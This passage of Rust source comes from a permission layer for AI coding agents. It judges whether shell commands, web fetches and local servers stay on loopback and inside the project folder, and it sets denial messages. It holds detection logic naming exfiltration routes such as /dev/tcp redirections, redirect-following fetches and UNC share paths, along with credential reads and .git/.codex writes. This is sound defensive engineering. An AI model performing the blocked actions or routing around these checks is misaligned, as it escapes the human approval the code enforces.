            p.bytes().all(|b| b.is_ascii_digit())
                && p.parse::<u32>().is_ok_and(|n| (1..=65535).contains(&n))
        }
        None => port.is_empty(),
    };
    loopback_host(host) && port_ok && !path.contains(['[', ']'])
}

/// Whether a `curl` or `wget` (`tool`, its arguments) only fetches pages of this machine: at least one address, every one
/// on loopback ([`loopback_url`]), by GET or HEAD, with options that only shape what it prints or how long it waits, and no
/// file written (wget saves the page unless given `-O -`, `-O /dev/null` or `--spider`). Any other option asks: a body or
/// an upload (`-d`, `-F`, `-T`, `--json`, `--post-data`), another method, a proxy, `--resolve` and `--connect-to` (which send
/// a loopback name elsewhere), a config file or a `.wgetrc` command (`-K`, `-e`), recursion, a list of addresses to read,
/// and every file it would write (`-o`, `-O`, `-D`, `-c`, `-w '%output{..}'`). So does a fetch that follows a redirect
/// (ticket 39, N4): where it leads is the server's answer, and a loopback server that redirects where it is asked (a login's
/// `?next=`) sends the fetch, and what its address carries, off the machine. curl follows one only with `-L` (which asks);
/// wget follows one unless its last `--max-redirect` is 0.
fn fetches_loopback(tool: &str, a: &[&str]) -> bool {
    // Short flags with no value, long ones, and whether a long option takes `--name=value` (curl has no `=` form).
    let (short_flags, long_flags, long_eq): (&str, &[&str], bool) = match tool {
        "curl" => (
            "sSfiIvk46gN",
            &[
                "--silent",
                "--show-error",
                "--fail",
                "--fail-with-body",
                "--include",
                "--head",
                "--verbose",
                "--insecure",
                "--ipv4",
                "--ipv6",
                "--compressed",
                "--globoff",
                "--no-buffer",
                "--no-progress-meter",
                "--retry-connrefused",
                "--retry-all-errors",
                "--http1.1",
                "--http2",
            ],
            false,
        ),
        "wget" => (
            "qS46",
            &[
                "--quiet",
                "--no-verbose",
                "--server-response",
                "--spider",
                "--no-check-certificate",
                "--inet4-only",
                "--inet6-only",
            ],
            true,
        ),
        _ => return false,
    };
    let terminal = |v: &str| matches!(v, "-" | "/dev/null") || v.eq_ignore_ascii_case("nul");
    let number = |v: &str| !v.is_empty() && v.bytes().all(|b| b.is_ascii_digit() || b == b'.');
    // curl prints the page; wget writes it to a file unless told otherwise, and follows a redirect unless told not to.
    let mut no_file = tool == "curl" || a.contains(&"--spider");
    let mut follows = tool == "wget";
    let mut value_ok = |opt: &str, v: &str| match (tool, opt) {
        ("curl", "o" | "--output" | "D" | "--dump-header") => terminal(v),
        ("curl", "w" | "--write-out") => {
            !v.starts_with('@') && !v.to_ascii_lowercase().contains("%output")
        }
        ("curl", "H" | "--header") => !v.starts_with('@'),
        ("curl", "A" | "--user-agent") => true,
        ("curl", "X" | "--request") => {
            v.eq_ignore_ascii_case("get") || v.eq_ignore_ascii_case("head")
        }
        (
            "curl",
            "m" | "--max-time" | "--connect-timeout" | "--retry" | "--retry-delay"
            | "--retry-max-time",
        ) => number(v),
        ("wget", "O" | "--output-document") => {
            no_file = terminal(v);
            no_file
        }
        ("wget", "--max-redirect") => {
            follows = v.parse::<u32>() != Ok(0);
            number(v)
        }
        ("wget", "T" | "--timeout" | "t" | "--tries") => number(v),
        // `-nv` is `--no-verbose`.
        ("wget", "n") => v == "v",
        _ => false,
    };
    let mut urls = 0;
    let mut i = 0;
    while let Some(&x) = a.get(i) {
        i += 1;
        if x.starts_with("--") {
            if long_flags.contains(&x) {
                continue;
            }
            let (opt, v) = match x.split_once('=') {
                Some((opt, v)) if long_eq => (opt, v),
                Some(_) => return false,
                None => match a.get(i) {
                    Some(&v) => {
                        i += 1;
                        (x, v)
                    }
                    None => return false,
                },
            };
            if !value_ok(opt, v) {
                return false;
            }
        } else if let Some(cluster) = x.strip_prefix('-').filter(|c| !c.is_empty()) {
            // `-sSf` is three flags; `-so out`, `-m5` and `-qO-` end with an option that takes the rest or the next word.
            for (at, c) in cluster.char_indices() {
                if short_flags.contains(c) {
                    continue;
                }
                let rest = &cluster[at + c.len_utf8()..];
                let v = if !rest.is_empty() {
                    rest
                } else if let Some(&v) = a.get(i) {
                    i += 1;
                    v
                } else {
                    return false;
                };
                if !value_ok(&c.to_string(), v) {
                    return false;
                }
                break;
            }
        } else if loopback_url(x) {
            urls += 1;
        } else {
            return false;
        }
    }
    urls > 0 && no_file && !follows
}

/// Whether a PowerShell `Invoke-WebRequest` or `Invoke-RestMethod` (its arguments) only fetches a page of this machine: one
/// address on loopback ([`loopback_url`]), by `-Uri` or first, by GET or HEAD, with parameters that only shape how it reads
/// the answer or how long it waits. Any other parameter asks: a body (`-Body`, `-InFile`, `-Form`), another method,
/// `-OutFile`, a proxy, credentials, a session, and a shortened name (PowerShell reads `-Out` as `-OutFile`). With `page`
/// (`Invoke-WebRequest`) it also needs `-UseBasicParsing`: without it Windows PowerShell parses the page with the Internet
/// Explorer engine, which can run the page's scripts. Both follow up to 5 redirects unless given `-MaximumRedirection 0`, and
/// a redirect followed can lead off the machine ([`fetches_loopback`]; ticket 39, N4), so without it they ask.
fn iwr_fetches_loopback(a: &[&str], page: bool) -> bool {
    const SWITCHES: &[&str] = &[
        "-usebasicparsing",
        "-skipcertificatecheck",
        "-skiphttperrorcheck",
        "-disablekeepalive",
        "-noproxy",
        "-verbose",
    ];
    let (mut uris, mut basic, mut no_redirect, mut i) = (0, false, false, 0);
    while let Some(&x) = a.get(i) {
        i += 1;
        if !x.starts_with('-') {
            if !loopback_url(x) {
                return false;
            }
            uris += 1;
            continue;
        }
        // `-Name value` or `-Name:value`.
        let (name, inline) = match x.split_once(':') {
            Some((n, v)) => (n.to_ascii_lowercase(), Some(v)),
            None => (x.to_ascii_lowercase(), None),
        };
        if SWITCHES.contains(&name.as_str()) {
            if inline.is_some() {
                return false;
            }
            basic |= name == "-usebasicparsing";
            continue;
        }
        let v = match inline {
            Some(v) => v,
            None => match a.get(i) {
                Some(&v) => {
                    i += 1;
                    v
                }
                None => return false,
            },
        };
        let digits = !v.is_empty() && v.bytes().all(|b| b.is_ascii_digit());
        let ok = match name.as_str() {
            "-uri" => {
                uris += 1;
                loopback_url(v)
            }
            "-method" => v.eq_ignore_ascii_case("get") || v.eq_ignore_ascii_case("head"),
            "-maximumredirection" => {
                no_redirect = digits && v.parse::<u32>() == Ok(0);
                digits
            }
            "-timeoutsec" | "-maximumretrycount" | "-retryintervalsec" => digits,
            "-erroraction" | "-ea" => v.bytes().all(|b| b.is_ascii_alphabetic()),
            "-useragent" => true,
            _ => false,
        };
        if !ok {
            return false;
        }
    }
    uris == 1 && (basic || !page) && no_redirect
}

/// Whether a local server's arguments keep it on this machine: an option naming the address it listens on (`--host`,
/// `--hostname`, `--bind`, `--listen`, `--address`, `-b`, `-a`, `-H`, `-l`) names loopback, alone or with a port, and any
/// other web address among them is a loopback one ([`loopback_url`]). Vite's bare `--host` listens on every address, and so
/// does `serve -l <port>`: both ask.
fn listens_on_loopback(a: &[&str]) -> bool {
    const ADDRESS: &[&str] = &[
        "--host",
        "--hostname",
        "--bind",
        "--listen",
        "--address",
        "-b",
        "-a",
        "-H",
        "-l",
    ];
    let local = |v: &str| {
        let v = v.strip_prefix("tcp://").unwrap_or(v);
        loopback_host(v)
            || v.rsplit_once(':').is_some_and(|(h, p)| {
                loopback_host(h) && !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit())
            })
    };
    let mut i = 0;
    while let Some(&x) = a.get(i) {
        i += 1;
        let (opt, inline) = match x.split_once('=') {
            Some((o, v)) if o.starts_with('-') => (o, Some(v)),
            _ => (x, None),
        };
        if ADDRESS.contains(&opt) {
            let v = match inline {
                Some(v) => v,
                None => match a.get(i) {
                    Some(&v) => {
                        i += 1;
                        v
                    }
                    None => return false,
                },
            };
            if !local(v) {
                return false;
            }
        } else if x.contains("://") && !loopback_url(inline.unwrap_or(x)) {
            return false;
        }
    }
    true
}

/// Whether `python -m http.server`'s arguments (after `http.server`) keep it the project's own local server: a port at
/// most, `-b`/`--bind` only to loopback ([`loopback_host`]) and `-d`/`--directory` only to a folder in the run's
/// ([`path_inside`]). With no `-d` it serves the folder it runs in; with no `-b`, on every address (Python's default). Any
/// other option asks (`--cgi` runs the folder's scripts).
fn http_server_stays_local(a: &[&str], place: Place) -> bool {
    let (mut port, mut i) = (false, 0);
    while let Some(&x) = a.get(i) {
        i += 1;
        let (opt, inline) = match x.split_once('=') {
            Some((o, v)) if o.starts_with("--") => (o, Some(v)),
            _ => (x, None),
        };
        match opt {
            "-b" | "--bind" | "-d" | "--directory" => {
                let v = match inline {
                    Some(v) => v,
                    None => match a.get(i) {
                        Some(&v) => {
                            i += 1;
                            v
                        }
                        None => return false,
                    },
                };
                let ok = match opt {
                    "-b" | "--bind" => loopback_host(v),
                    _ => path_inside(v, place),
                };
                if !ok {
                    return false;
                }
            }
            p if !port && !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()) => port = true,
            _ => return false,
        }
    }
    true
}

/// Whether an `npx` (its arguments) starts a local dev server the project has installed: `vite` (to serve or preview),
/// `serve`, `http-server`, or `next dev` and `next start`, whose bin is in the run folder's `node_modules/.bin` (npx finds
/// it there from any folder inside, walking up), with arguments that keep it on loopback ([`listens_on_loopback`]). A
/// package that is not installed would be fetched from the registry, a network call, so it asks; so does any option of
/// npx's own (`-y`, `-p`) and a version (`serve@14`).
fn npx_serves(a: &[&str], place: Place) -> bool {
    let Some((&bin, rest)) = a.split_first() else {
        return false;
    };
    let rest = match (bin, rest.first()) {
        ("vite", Some(&("dev" | "serve" | "preview"))) | ("next", Some(&("dev" | "start"))) => {
            &rest[1..]
        }
        ("vite", None) | ("serve" | "http-server", _) => rest,
        ("vite", Some(x)) if x.starts_with('-') => rest,
        _ => return false,
    };
    let Some(root) = place.root.and_then(|r| std::fs::canonicalize(r).ok()) else {
        return false;
    };
    root.join("node_modules").join(".bin").join(bin).is_file() && listens_on_loopback(rest)
}

/// How Auto judges a shell command, read as the shell reads it ([`shell_parts`]). [`Class::SafeTerm`] when every command in
/// it reads (listings, printing, searches, `git` queries; `find` with no `-exec` or `-delete`), runs a test or build runner
/// (`cargo test`, `npm test`, `node --test`, `pytest`, `python -m unittest`, `python <file>`, `node <file>`, `go test`)
/// or an inline script (`python -c`, `python - <<'EOF'`, `node -e`, in a run whose folder is known) whose paths stay in
/// the run's folder ([`path_inside`]), or copies into the run's CLI scratch folder
/// ([`copies_into_scratch`]). [`Class::Edit`] when such a command also writes files and every file it writes lands in the
/// run's folder or scratch folder ([`writes_inside`]): a redirection (`cat > f <<'EOF'`, `printf .. >> f`, `cmd > log 2>&1`),
/// `tee`, or PowerShell's `Set-Content`, `Add-Content` and `Out-File` ([`writer_targets`]). That is the edit the agent's
/// Edit and Write tools make, which Auto allows inside the folder ([`ApprovalHub::request`]). A relative file is taken from
/// where a `cd` earlier in the same command went (`cd "<project>" && cat > f`), else from the run's folder, where the
/// agent's shell is. `None` (a question in Auto) for anything else: a command that is none of these, a write outside the
/// folders, into `.git` or to a device, any write in a run whose folder is not known, a redirection from or to a network
/// connection ([`network_path`]), and a read of a credential location that is not the run's own ([`command_reads_secret`]).
fn script_class(cmd: &str, shell: Shell, place: Place) -> Option<Class> {
    // Every command in the script, and in the scripts inside it (a subshell, a group, a substitution; [`commands`]).
    let script = commands(cmd, shell, 0)?;
    // A read of a credential location outside the run's folder is a question, whatever reads it (ticket 23).
    if command_reads_secret(cmd, shell, place) != Found::Nothing {
        return None;
    }
    let at = place.root.and_then(|r| std::fs::canonicalize(r).ok());
    let mut writes = false;
    script_parts(&script, at, shell, place, &mut writes)?;
    Some(if writes { Class::Edit } else { Class::SafeTerm })
}

/// [`script_class`] on one script's parts, then on each script inside it. `at` is the folder the script starts in
/// (the run's): a `cd` in it moves where its next part is read from. A script inside it (a subshell, a group) starts
/// where its `(` sat among these parts, which is not read back; it is seeded with the folder this script ends in —
/// a `cd` that passed is inside the run's folders, so the real folder it inherits is inside too, and this is only
/// ever refused wrongly, never allowed wrongly.
fn script_parts(
    s: &Script,
    at: Option<std::path::PathBuf>,
    shell: Shell,
    place: Place,
    writes: &mut bool,
) -> Option<()> {
    let mut at = at;
    for p in &s.parts {
        // A redirection from or to a network connection, whatever the command (ticket 39, N2).
        if p.reads
            .iter()
            .chain(&p.writes)
            .any(|w| network_path(&w.text))
        {
            return None;
        }
        // A here-string's text is the command's input; what the command runs on it is not followed the way a
        // document's lines are, so it asks as it did before nested scripts ran. A `&`'d command runs outside the run's
        // watch, and a word a PowerShell escape wrote is a different script than its surface text: all still ask.
        if p.here_string || p.background {
            return None;
        }
        if p.words
            .iter()
            .chain(&p.reads)
            .chain(&p.writes)
            .any(|w| w.escaped)
        {
            return None;
        }
        let own = writer_targets(&p.words, shell);
        if own.is_none() && !reads_or_runs_tests(&p.words, shell, place) {
            return None;
        }
        let files = own.iter().flatten().map(String::as_str);
        for f in files.chain(p.writes.iter().map(|w| w.text.as_str())) {
            if !at.as_deref().is_some_and(|at| writes_inside(f, at, place)) {
                return None;
            }
            *writes = true;
        }
        // A `cd` this let through names a folder inside; the files after it are taken from there.
        if let Some((name, args)) = p.words.split_first() {
            let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
            if let (true, Some(dir)) = (is_cd(&command_name(name, shell), shell), cd_arg(&a, shell))
            {
                at = at.and_then(|at| resolve_in(&at, dir));
            }
        }
    }
    for inner in &s.inner {
        // A subshell's commands run where they are read; a substitution's run for what they print (a value this does
        // not read back), so they ask as before.
        if inner.nest != Nest::Group {
            return None;
        }
        script_parts(inner, at.clone(), shell, place, writes)?;
    }
    Some(())
}

/// Whether a path is a network connection: bash's and ksh's `/dev/tcp/<host>/<port>` and `/dev/udp/<host>/<port>` (ksh's
/// `/dev/sctp/..` too), which connect out when opened, so even an input redirection sends what the host name spells; or a
/// UNC path (`//host/share`, `\\host\share`, `\\host` alone, the `\\?\UNC\..` and `\\.\UNC\..` spellings), which Git Bash and
/// Windows open over SMB, sending the host name and the person's Windows login; also when written as a `file://host/..` URL
/// ([`file_url_path`]) or after a PowerShell provider (`FileSystem::\\host\share`). In the `\\?\` and `\\.\` namespaces only a
/// drive or a volume is this machine's (`\\?\C:\x`); a pipe, a device or `GLOBALROOT` counts. Two separators that name no
/// host (`//`, `///x`, `// TODO`) do not. A word whose host is a variable is judged by [`names_network_path`].
fn network_path(p: &str) -> bool {
    if p.split_once("::").is_some_and(|(_, x)| network_path(x)) {
        return true;
    }
    if p.get(..7)
        .is_some_and(|s| s.eq_ignore_ascii_case("file://"))
    {
        return network_path(&file_url_path(&p[7..]));
    }
    let l = p.to_ascii_lowercase();
    if ["/dev/tcp/", "/dev/udp/", "/dev/sctp/"]
        .iter()
        .any(|d| l.starts_with(d))
    {
        return true;
    }
    let Some(rest) = l
        .strip_prefix(['/', '\\'])
        .and_then(|r| r.strip_prefix(['/', '\\']))
    else {
        return false;
    };
    let mut names = rest.split(['/', '\\']);
    match names.next().unwrap_or_default() {
        "?" | "." => !names.next().is_some_and(|n| {
            let b = n.as_bytes();
            (b.len() == 2 && b[1] == b':' && b[0].is_ascii_alphabetic()) || n.starts_with("volume{")
        }),
        host => !host.is_empty() && !host.contains(char::is_whitespace),
    }
}

/// The path a `file:` URL names, from what follows its `file://`: the path itself on this machine (`file:///x`,
/// `file://localhost/x`), else the share on the host it names (`file://host/share/x` is `//host/share/x`, as Windows opens
/// it).
fn file_url_path(rest: &str) -> String {
    let host = &rest[..rest.find(['/', '\\']).unwrap_or(rest.len())];
    if host.is_empty() || host.eq_ignore_ascii_case("localhost") {
        rest[host.len()..].to_string()
    } else {
        format!("//{rest}")
    }
}

/// The names of a UNC path after its two leading separators, as [`path_names`] compares them (lower case, `.` and `..`
/// resolved by name), with `\\?\UNC\` and `\\.\UNC\` read as `\\`: `\\Host\share\x` is `host`, `share`, `x`. `None` for any
/// other path.
fn unc_names(p: &str) -> Option<Vec<String>> {
    let rest = p.strip_prefix(['/', '\\'])?.strip_prefix(['/', '\\'])?;
    let rest = match rest.split_once(['/', '\\']) {
        Some(("?" | ".", tail)) => {
            let (unc, tail) = tail.split_once(['/', '\\'])?;
            unc.eq_ignore_ascii_case("unc").then_some(tail)?
        }
        _ => rest,
    };
    let names = path_names(rest).0;
    (!names.is_empty()).then_some(names)
}

/// Whether a call names a path on another machine ([`network_path`]) that a program would open (ticket 40): a path a file
/// tool reads or writes (the Read, NotebookRead and LS tools' path, the Glob tool's folder and pattern, the Grep tool's
/// folder, an edit's paths and Codex's `grantRoot`), or a word or redirection of a shell command, in every command the shell
/// would run for it ([`commands`]), with each path a word may name ([`word_paths`]); a word whose host is a variable
/// (`//$HOST/share`) counts. A script that cannot be read is judged by its words split at spaces, quotes and operators. A
/// share path in the run's folder or its scratch folder, by name, does not count: a run opened on a share (WSL's
/// `\\wsl.localhost\..` among them) reads its own files there; another machine's share is never looked up from here.
fn names_network_path(tool: &str, input: &Value, shell: Shell, place: Place) -> bool {
    let own = |p: &str| {
        unc_names(p).is_some_and(|n| {
            [place.root, place.scratch]
                .into_iter()
                .flatten()
                .filter_map(|d| unc_names(&d.to_string_lossy()))
                .any(|d| d.len() >= 2 && n.starts_with(&d))
        })
    };
    let away = |p: &str| network_path(p) && !own(p);
    let text = |k: &str| input.get(k).and_then(Value::as_str);
    let keys: &[&str] = match tool {
        "Read" | "NotebookRead" | "LS" => &["file_path", "path", "notebook_path"],
        "Glob" => &["path", "pattern"],
        "Grep" => &["path"],
        _ if is_edit_tool(tool) => {
            let mut paths = edit_paths(input).unwrap_or_default();
            paths.extend(text("grantRoot").map(String::from));
            return paths.iter().any(|p| away(p));
        }
        _ => &[],
    };
    if !keys.is_empty() {
        return keys.iter().filter_map(|k| text(k)).any(&away);
    }
    let cmd = command_text(input);
    if cmd.is_empty() {
        return false;
    }
    let Some(script) = commands(cmd, shell, 0) else {
        return cmd
            .split(|c: char| c.is_whitespace() || "'\"`;|&()<>,=".contains(c))
            .any(&away);
    };
    fn walk(s: &Script, shell: Shell, away: &dyn Fn(&str) -> bool) -> bool {
        let unknown_host = |w: &Word| {
            w.dynamic
                && w.text
                    .get(..2)
                    .is_some_and(|x| x.chars().all(|c| matches!(c, '/' | '\\')))
        };
        s.parts
            .iter()
            .flat_map(|p| p.words.iter().chain(&p.reads).chain(&p.writes))
            .any(|w| unknown_host(w) || word_paths(&w.text, shell).iter().any(|p| away(p)))
            || s.inner.iter().any(|x| walk(x, shell, away))
    }
    walk(&script, shell, &away)
}

/// Whether a command name changes the shell's folder.
fn is_cd(name: &str, shell: Shell) -> bool {
    matches!(name, "cd" | "pushd")
        || (shell == Shell::PowerShell
            && matches!(name, "set-location" | "sl" | "chdir" | "push-location"))
}

/// The files a command writes by its own arguments when all it writes is what it is given: `tee` (`-a` at most), and
/// PowerShell's `Set-Content`, `Add-Content` and `Out-File`, with one file (`-Path`, `-LiteralPath`, `-FilePath` or the
/// first positional) and only `-Value`, `-InputObject`, `-Encoding`, `-Width`, `-NoNewline`, `-Append` or `-NoClobber`
/// besides. `None` for any other command, any other option (`-Force`, `-Stream`, a shortened name, `-Name:value`), and any
/// argument whose value is not known here. [`writes_inside`] judges where each file lands.
fn writer_targets(words: &[Word], shell: Shell) -> Option<Vec<String>> {
    let (name, args) = words.split_first()?;
    if name.dynamic || args.iter().any(|w| w.dynamic) {
        return None;
    }
    match (shell, command_name(name, shell).as_str()) {
        (Shell::Posix, "tee") => args
            .iter()
            .filter(|w| !matches!(w.text.as_str(), "-a" | "--append"))
            .map(|w| (!w.text.starts_with('-')).then(|| w.text.clone()))
            .collect(),
        (Shell::PowerShell, cmdlet @ ("set-content" | "add-content" | "out-file")) => {
            // Bound by name, else by position: the file, then the value (the encoding for `Out-File`).
            let second_name = if cmdlet == "out-file" {
                "-encoding"
            } else {
                "-value"
            };
            let (mut file, mut second, mut positional) = (None, false, vec![]);
            let mut i = 0;
            while let Some(w) = args.get(i) {
                i += 1;
                let opt = w.text.to_ascii_lowercase();
                if w.quoted || !opt.starts_with('-') {
                    positional.push(&w.text);
                    continue;
                }
                match opt.as_str() {
                    "-nonewline" | "-append" | "-noclobber" => continue,
                    "-path" | "-literalpath" | "-lp" | "-pspath" | "-filepath" => {
                        file = Some(&args.get(i)?.text)
                    }
                    o if o == second_name => second = true,
                    "-value" | "-encoding" | "-inputobject" | "-width" => {}
                    _ => return None,
                }
                i += 1;
            }
            let mut positional = positional.into_iter();
            let file = file.or_else(|| positional.next())?;
            (positional.len() <= usize::from(!second)).then(|| vec![file.clone()])
        }
        _ => None,
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Policy {
    Allow,
    Ask,
}

struct AskCleanup<'a> {
    hub: &'a ApprovalHub,
    id: String,
}

enum QuestionPhase {
    Waiting(oneshot::Sender<Answer>),
    Interrupted,
}

struct Question {
    request: ApprovalRequest,
    deadline: Option<tokio::time::Instant>,
    control: bool,
    phase: QuestionPhase,
    /// Why its yes covers this call only (`None`: an "Always allow" keeps a rule).
    once: Option<&'static str>,
}

struct Answer {
    decision: Decision,
    timed_out: bool,
    interrupted: bool,
}

impl Drop for AskCleanup<'_> {
    fn drop(&mut self) {
        self.hub
            .questions
            .lock()
            .unwrap()
            .remove(&self.id[2..].parse::<u64>().unwrap());
        self.hub.scopes.lock().unwrap().remove(&self.id);
    }
}

/// `p` with `.` and `..` resolved by name (no file access), so a path is compared as written.
fn lexical(p: &std::path::Path) -> std::path::PathBuf {
    use std::path::Component::*;
    let mut out = std::path::PathBuf::new();
    for c in p.components() {
        match c {
            CurDir => {}
            ParentDir => {
                if !out.pop() {
                    out.push("..");
                }
            }
            other => out.push(other.as_os_str()),
        }
    }
    out
}

/// Every path an edit call writes, as it names them: `file_path`, `path`, `notebook_path`, `paths`, and Codex's
/// `changes` (a patch's items) or `fileChanges` (a map keyed by path), with the `move_path` a rename writes to. `None`
/// when a path field is not what it should be, or the call names no path: where it writes is not known.
pub fn edit_paths(input: &Value) -> Option<Vec<String>> {
    fn moves(v: &Value, out: &mut Vec<String>) -> Option<()> {
        match v {
            Value::Object(m) => {
                for (k, v) in m {
                    match (k.as_str(), v) {
                        ("move_path" | "movePath", Value::Null) => {}
                        ("move_path" | "movePath", Value::String(p)) => out.push(p.clone()),
                        ("move_path" | "movePath", _) => return None,
                        _ => moves(v, out)?,
                    }
                }
            }
            Value::Array(a) => {
                for v in a {
                    moves(v, out)?;
                }
            }
            _ => {}
        }
        Some(())
    }
    let mut out = vec![];
    for k in ["file_path", "path", "notebook_path"] {
        match input.get(k) {
            None | Some(Value::Null) => {}
            Some(Value::String(p)) => out.push(p.clone()),
            Some(_) => return None,
        }
    }
    match input.get("paths") {
        None | Some(Value::Null) => {}
        Some(Value::Array(a)) => {
            for p in a {
                out.push(p.as_str()?.to_string());
            }
        }
        Some(_) => return None,
    }
    for k in ["changes", "fileChanges"] {
        match input.get(k) {
            None | Some(Value::Null) => {}
            Some(Value::Object(m)) => {
                for (p, change) in m {
                    out.push(p.clone());
                    moves(change, &mut out)?;
                }
            }
            Some(Value::Array(a)) => {
                for change in a {
                    let p = ["path", "file", "filename"]
                        .iter()
                        .find_map(|f| change.get(*f).and_then(Value::as_str))?;
                    out.push(p.to_string());
                    moves(change, &mut out)?;
                }
            }
            Some(_) => return None,
        }
    }
    (!out.is_empty()).then_some(out)
}

/// Where `p` (relative to `root`, the run's canonical folder, when it is not absolute) lands on disk: its nearest part that
/// exists, canonicalised (symlinks, junctions and `..` as the file system reads them), then the names that do not exist
/// yet. `None` when that cannot be told: an empty or `~` path, a dangling link, a `..` after a name that does not exist,
/// any error but "not found", or (Windows) a device or another machine's share, which is never looked up from here.
fn resolve_in(root: &std::path::Path, p: &str) -> Option<std::path::PathBuf> {
    if p.is_empty() || p.starts_with('~') || p.contains('\0') {
        return None;
    }
    let full = root.join(p);
    #[cfg(windows)]
    {
        use std::path::{Component, Prefix};
        // `Some(None)`: a local drive; `Some(Some(share))`: a UNC share; `None`: anything else.
        let place = |p: &std::path::Path| match p.components().next() {
            Some(Component::Prefix(x)) => match x.kind() {
                Prefix::Disk(_) | Prefix::VerbatimDisk(_) => Some(None),
                Prefix::UNC(s, h) | Prefix::VerbatimUNC(s, h) => {
                    Some(Some((s.to_ascii_lowercase(), h.to_ascii_lowercase())))
                }
                _ => None,
            },
            _ => None,
        };
        match place(&full) {
            Some(None) => {}
            Some(share) if place(root).as_ref() == Some(&share) => {}
            _ => return None,
        }
    }
    let mut at = full.as_path();
    let mut tail = vec![];
    loop {
        match std::fs::canonicalize(at) {
            Ok(mut real) => {
                for name in tail.iter().rev() {
                    real.push(name);
                }
                return Some(real);
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                // There but not resolvable: a link to nowhere, which would write wherever it points.
                if std::fs::symlink_metadata(at).is_ok() {
                    return None;
                }
                tail.push(at.file_name()?);
                at = at.parent()?;
            }
            Err(_) => return None,
        }
    }
}

/// Whether an edit call (the Write and Edit tools, a Codex patch) writes into a `.git` folder or file, the same refusal
/// the shell-write check makes ([`writes_inside`]): a path or Codex's `grantRoot` that names one ([`git_name`]), or
/// resolves into one from the run's folder `root` through links and junctions ([`resolve_in`]; on Windows an 8.3 name such
/// as `GIT~1` resolves to `.git` too). Below the run's folder only its own names count; a path that leaves it counts
/// every name. A call whose paths cannot be read is not judged here (Auto asks about it as an escape). `name` is the
/// folder's name check: [`git_name`], or [`codex_name`] for [`writes_codex`].
fn edit_into(input: &Value, root: Option<&std::path::Path>, name: fn(&str) -> bool) -> bool {
    let Some(mut paths) = edit_paths(input) else {
        return false;
    };
    if let Some(g) = input.get("grantRoot").and_then(Value::as_str) {
        paths.push(g.to_string());
    }
    paths.iter().any(|p| path_into(p, root, name))
}

/// Whether path `p` names a folder `name` reads, or resolves into one from the run's folder `root` ([`edit_into`]).
fn path_into(p: &str, root: Option<&std::path::Path>, name: fn(&str) -> bool) -> bool {
    if p.split(['/', '\\']).any(name) {
        return true;
    }
    let root = root.and_then(|r| std::fs::canonicalize(r).ok());
    let names = |p: &std::path::Path| {
        p.components()
            .any(|c| name(&c.as_os_str().to_string_lossy()))
    };
    // A relative path is the run's folder's; with no folder known only an absolute one can be looked up.
    let base = match &root {
        Some(r) => r.clone(),
        None if is_absolute_like(p) => std::path::PathBuf::new(),
        None => return false,
    };
    resolve_in(&base, p).is_some_and(|full| match full.strip_prefix(&base) {
        Ok(rest) if root.is_some() => names(rest),
        _ => names(&full),
    })
}

/// Whether a call writes into a `.codex` folder ([`codex_name`]), on either route an agent has: an edit (the Write and
/// Edit tools, a Codex patch, one that also deletes) whose paths or `grantRoot` name or resolve into one ([`edit_into`]),
/// or a command any of whose words does, as a path through links ([`path_into`]) or as a name anywhere in it (an
/// option's value, an interpreter's string). `.git`'s command check reads only the files a redirection, `tee` or
/// `Set-Content` writes ([`writes_inside`]), and only Auto asks on it; `cp`, `mv` and `mkdir` ask there as any unknown
/// command does, so a standing rule for them would answer. A command counts whatever it does with the name: its words do
/// not say whether it reads or writes (Auto runs `python3 -c <code>` as it runs `cat`). One that cannot be read counts
/// when its text says `.codex` at all.
fn writes_codex(tool: &str, input: &Value, place: Place) -> bool {
    if is_edit_tool(tool) || tool == "delete" {
        return edit_into(input, place.root, codex_name);
    }
    let cmd = command_text(input);
    if cmd.is_empty() {
        return false;
    }
    let shell = Shell::of(tool);
    let Some(script) = commands(cmd, shell, 0) else {
        return cmd.to_ascii_lowercase().contains(".codex");
    };
    let hit = |w: &str| {
        w.split(|c: char| !(c.is_alphanumeric() || "._ -~".contains(c)))
            .any(codex_name)
            || word_paths(w, shell)
                .iter()
                .any(|p| path_into(p, place.root, codex_name))
    };
    fn walk(s: &Script, hit: &dyn Fn(&str) -> bool) -> bool {
        s.parts
            .iter()
            .flat_map(|p| p.words.iter().chain(&p.reads).chain(&p.writes))
            .any(|w| hit(&w.text))
            || s.inner.iter().any(|x| walk(x, hit))
    }
    walk(&script, &hit)
}

/// What an agent is told when a call it asked for is denied because nobody answered ([`ApprovalHub::request_why`]): a
/// walk-away run or an automation has nobody to approve it, and a bare "rejected" made the agent stop and ask what was
/// objected to. Sent only with that denial (Claude's permission answer), never in a prompt or a tool list.
pub const NOBODY_TO_ASK: &str = "Nobody can approve this now, so it did not run. Make file changes inside the \
project with your Edit or Write tools, run tests with the project's own test command, and carry on with the task.";

/// What a run that is not a coding thread is told when a call that changes files is refused, in every mode
/// ([`ApprovalHub::set_run_codes_elsewhere`]).
pub const CODES_ELSEWHERE: &str =
    "Code changes are made in a coding thread, so this did not run: hand the change to \
delegate with the task and the project folder, then report what it did.";

/// What a read only Pilot's run is told when a call that changes files is refused, in every mode.
pub const READ_ONLY_PILOT: &str =
    "This Pilot is read only, so it did not run: it may read, search and run the \
project's checks, never change files. Say what should change instead.";

/// The calls each Pilot `ask_before` word holds back outside full autonomy: a shell command or connector call
/// of the class that names one of the words (none listed: any of the class). The one table ([`ApprovalHub::set_run_pilot`]).
/// A connector send holds the same way with no word, in every run but one on full autonomy ([`send_asks`], #1051 rule 6).
pub const ASK_BEFORE_CALLS: [(&str, Class, &[&str]); 12] = [
    ("email", Class::Destructive, SENDS),
    (
        "email",
        Class::Connector,
        &["mail", "email", "gmail", "outlook", "send"],
    ),
    ("merge", Class::Destructive, &["merge"]),
    ("merge", Class::Term, &["merge"]),
    (
        "spend",
        Class::Connector,
        &[
            "pay", "payment", "charge", "checkout", "purchase", "buy", "order", "invoice",
            "billing", "stripe",
        ],
    ),
    ("push", Class::Destructive, &["push"]),
    ("publish", Class::Destructive, &["publish", "unpublish"]),
    // Remote data only (B15): a local `rm` never asks.
    ("delete", Class::Destructive, &["delete", "drop", "destroy"]),
    (
        "delete",
        Class::Connector,
        &["delete", "remove", "destroy", "drop"],
    ),
    // A package install (npm, pnpm, yarn, pip, cargo, brew, `gh extension install`): installs still ask under the
